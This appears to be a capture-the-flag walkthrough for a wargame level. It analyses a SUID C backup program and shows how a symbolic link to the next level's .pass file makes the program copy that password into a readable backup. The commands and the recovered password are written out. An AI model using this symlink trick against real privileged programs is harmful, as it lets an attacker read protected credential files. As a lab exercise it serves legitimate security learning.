## =================== LEVEL08 WALKTHROUGH ===================

## Source Code Analysis

The program:

1. Opens a log file.
2. Opens the file supplied by the user (`argv[1]`).
3. Creates a backup file inside `./backups/`.
4. Copies the input file into the backup file.
5. Logs the end of the operation.

The destination path is always constructed as:

```c
memcpy(path, "./backups/", 11);
strncat(path, argv[1], 99 - strlen("./backups/"));
```

Therefore, the backup filename is always:

```text
./backups/<argv[1]>
```

This means `argv[1]` must not require intermediate directories (e.g. /tmp/test), otherwise the program attempts to create a path such as ./backups//tmp/test, which fails because those intermediate directories do not exist inside ./backups.

---

## Important Observations

The binary is SUID:

```text
-rwsr-s---+ 1 level09 users level08
```

So although we execute the program as `level08`, it runs with the **effective UID of `level09`**, allowing it to read files owned by `level09`.

Also, `fopen()` automatically follows symbolic links.

---

## Exploitation

Create a symbolic link pointing to the password file:

```bash
ln -s ../level09/.pass pass_link
```

Run the program:

```bash
./level08 pass_link
```

The program:

* opens `pass_link`, which resolves to `../level09/.pass`;
* creates the backup file `./backups/pass_link`;
* copies the password into it.

Finally, read the copied password:

```bash
cat backups/pass_link
```

Output:

```text
fjAwpJNs2vvkFLRebEvAQ2hFZ4uQBWfHRsP62d8S
```

